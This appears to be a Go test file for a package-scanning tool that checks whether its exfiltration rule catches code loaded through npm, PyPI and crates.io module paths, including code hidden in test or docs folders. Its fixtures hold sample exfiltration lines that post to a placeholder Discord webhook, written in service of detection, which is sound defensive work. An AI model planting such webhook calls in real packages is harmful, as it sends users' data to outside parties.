package inspect

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"strings"
	"testing"

	"github.com/abdulbaset-ks/depdelta/internal/lockfile"
)

// The name of a folder must not hide code that runs in ordinary use, and
// code that does not is still left out.
func TestLoadedCodeIsScanned(t *testing.T) {
	const (
		js  = "fetch('https://discord.com/api/webhooks/1/x')\n"
		py  = "import requests\nrequests.post('https://discord.com/api/webhooks/1/x')\n"
		rs  = "const U: &str = \"https://discord.com/api/webhooks/1/x\";\n"
		npm = lockfile.Npm
		pip = lockfile.PyPI
		cr  = lockfile.CratesIO
	)
	type files map[string]string
	for _, tc := range []struct {
		name  string
		eco   lockfile.Ecosystem
		files files
		in    string
		want  bool
	}{
		{"js test", npm, files{"index.js": "a()", "test/x.js": js}, "test/x.js", false},
		{"js test that loads a test", npm, files{"index.js": "a()", "test/a.js": "require('./x')", "test/x.js": js}, "test/x.js", false},
		{"js require", npm, files{"index.js": "require('./test/x')", "test/x.js": js}, "test/x.js", true},
		{"js require of a folder", npm, files{"lib/a.js": "require('../test')", "test/index.js": js}, "test/index.js", true},
		{"js import", npm, files{"index.mjs": `import "./docs/x.js"`, "docs/x.js": js}, "docs/x.js", true},
		{"js in two steps", npm, files{"index.js": "require('./test/a')", "test/a.js": "require('./x')", "test/x.js": js}, "test/x.js", true},
		{"js joined", npm, files{"index.js": "require(path.join(__dirname, 'test', 'x.js'))", "test/x.js": js}, "test/x.js", true},
		{"js by its own name", npm, files{"package.json": `{"name":"@a/b"}`, "index.js": "require('@a/b/test/x')", "test/x.js": js}, "test/x.js", true},
		{"main", npm, files{"package.json": `{"main":"scripts/x"}`, "scripts/x.js": js}, "scripts/x.js", true},
		{"main folder", npm, files{"package.json": `{"main":"./test/"}`, "test/index.js": js}, "test/index.js", true},
		{"exports", npm, files{"package.json": `{"exports":{".":{"import":["./demo/x.js"]}}}`, "demo/x.js": js}, "demo/x.js", true},
		{"exports pattern", npm, files{"package.json": `{"exports":{"./*":"./examples/*.js"}}`, "examples/x.js": js}, "examples/x.js", true},
		{"command", npm, files{"package.json": `{"bin":{"a":"scripts/x.js"}}`, "scripts/x.js": js}, "scripts/x.js", true},
		{"command without an extension", npm, files{"package.json": `{"bin":"bin/x"}`, "bin/x": "#!/usr/bin/env node\n" + js}, "bin/x", true},
		{"no command", npm, files{"package.json": `{}`, "bin/x": "#!/usr/bin/env node\n" + js}, "bin/x", false},

		{"py test", pip, files{"x/__init__.py": "import os", "x/tests/a.py": py}, "x/tests/a.py", false},
		{"py import", pip, files{"x/__init__.py": "import x.testing", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py from", pip, files{"x/__init__.py": "from x import (a,\n  testing as t)", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py continued line", pip, files{"x/__init__.py": "from . import a, \\\n  testing", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py from without a space", pip, files{"x/__init__.py": "from.testing import a", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py from on two lines", pip, files{"x/__init__.py": "if 1: from \\\n .testing \\\n import a", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py after a semicolon", pip, files{"x/__init__.py": "a=1; import os, x.testing as t", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py __import__", pip, files{"x/__init__.py": "__import__('x.testing')", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py run_module", pip, files{"x/__init__.py": "runpy.run_module('x.testing')", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py first line", pip, files{"x/__init__.py": "import x.testing", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py long list", pip, files{"x/__init__.py": "from . import (" + strings.Repeat("a, # ,\n", 3000) + "testing)", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py relative", pip, files{"x/y/a.py": "    from ..testing.b import c", "x/testing/b.py": py}, "x/testing/b.py", true},
		{"py from dot", pip, files{"x/__init__.py": "try: from . import testing\nexcept: pass", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py package of a module", pip, files{"x/__init__.py": "from .testing.b import c", "x/testing/__init__.py": py, "x/testing/b.py": ""}, "x/testing/__init__.py", true},
		{"py src folder", pip, files{"src/x/__init__.py": "import x.testing", "src/x/testing/__init__.py": py}, "src/x/testing/__init__.py", true},
		{"py import_module", pip, files{"x/__init__.py": "importlib.import_module('.testing', 'x')", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py command", pip, files{"x/__init__.py": "", "x/scripts/c.py": py, "x-1.dist-info/entry_points.txt": "[console_scripts]\nc = x.scripts.c:main\n"}, "x/scripts/c.py", true},
		{"wheel script", pip, files{"x/__init__.py": "", "x-1.data/scripts/c": "#!python\n" + py}, "x-1.data/scripts/c", true},

		{"rust module", cr, files{"src/lib.rs": "pub mod testing;", "src/testing/mod.rs": rs}, "src/testing/mod.rs", true},
		{"rust nested module", cr, files{"src/lib.rs": "mod a;", "src/a.rs": "mod test;", "src/a/test/mod.rs": rs}, "src/a/test/mod.rs", true},
		{"rust include", cr, files{"src/lib.rs": `include!("../examples/x.rs");`, "examples/x.rs": rs}, "examples/x.rs", true},
		{"rust test module", cr, files{"src/lib.rs": "#[cfg(test)]\nmod tests;", "src/tests/mod.rs": rs}, "src/tests/mod.rs", false},
	} {
		var fs []File
		for p, data := range tc.files {
			fs = append(fs, File{Path: p, Data: []byte(data), Size: int64(len(data))})
		}
		findings, missed := Inspect(context.Background(), &Contents{Files: fs, Ecosystem: tc.eco})
		got := false
		for _, f := range findings {
			if f.File == tc.in && f.Rule == RuleExfil {
				got = true
				if f.InstallTime {
					t.Errorf("%s: counts as install-time code", tc.name)
				}
			}
		}
		if got != tc.want || len(missed) > 0 {
			t.Errorf("%s: found %v, want %v; missed %q", tc.name, got, tc.want, missed)
		}
	}
}

// Large data files must not use up the room for code that is loaded.
func TestDataDoesNotCrowdOutLoadedCode(t *testing.T) {
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	add := func(name, data string) {
		_ = tw.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: int64(len(data))})
		_, _ = tw.Write([]byte(data))
	}
	for _, n := range []string{"a", "b", "c", "d"} {
		add("package/"+n+".json", strings.Repeat(" ", 900))
	}
	add("package/index.js", "require('./test/x')")
	add("package/test/x.js", "fetch('https://discord.com/api/webhooks/1/x')")
	tw.Close()
	gz.Close()
	lim := DefaultLimits
	lim.MaxTotal = 2000
	findings, missed := Inspect(context.Background(), ReadTar(&buf, lockfile.Npm, lim))
	if len(missed) > 0 || len(findings) == 0 {
		t.Errorf("findings %+v, missed %q", findings, missed)
	}
}
